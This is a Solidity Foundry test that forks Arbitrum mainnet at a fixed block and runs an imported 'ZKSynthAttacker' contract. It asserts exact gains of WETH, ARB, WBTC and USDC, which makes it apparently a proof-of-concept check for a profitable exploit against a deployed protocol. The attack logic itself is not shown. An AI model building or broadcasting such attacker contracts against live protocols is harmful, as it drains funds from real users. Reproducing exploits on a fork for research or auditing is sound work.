// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "../BroadcastZKSynth.s.sol";
interface VmT {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function deal(address who, uint256 newBalance) external;
}
contract BroadcastContractTest {
    VmT constant vm = VmT(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    receive() external payable {}
    function test_BroadcastContract() public {
        vm.createSelectFork(vm.envOr("ARBITRUM_RPC_URL", string("https://arb1.arbitrum.io/rpc")), 537924627);
        vm.deal(address(this), 1 ether);
        address WETH=0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
        address ARB=0x912CE59144191C1204E64559FE8253a0e49E6548;
        address WBTC=0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f;
        address USDC=0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
        uint256 w0=IERC20(WETH).balanceOf(address(this));
        uint256 a0=IERC20(ARB).balanceOf(address(this));
        uint256 b0=IERC20(WBTC).balanceOf(address(this));
        uint256 u0=IERC20(USDC).balanceOf(address(this));
        ZKSynthAttacker a = new ZKSynthAttacker();
        a.execute{value: 0.004 ether}();
        uint256 w=IERC20(WETH).balanceOf(address(this))-w0;
        uint256 arb=IERC20(ARB).balanceOf(address(this))-a0;
        uint256 wbtc=IERC20(WBTC).balanceOf(address(this))-b0;
        uint256 usdc=IERC20(USDC).balanceOf(address(this))-u0;
        emit log_named_uint("delta_WETH_total_incl_seed", w);
        emit log_named_uint("delta_ARB", arb);
        emit log_named_uint("delta_WBTC", wbtc);
        emit log_named_uint("delta_USDC", usdc);
        require(w == 5220254889400487, "WETH");
        require(arb == 1e16, "ARB");
        require(wbtc == 2, "WBTC");
        require(usdc == 101000, "USDC");
    }
}
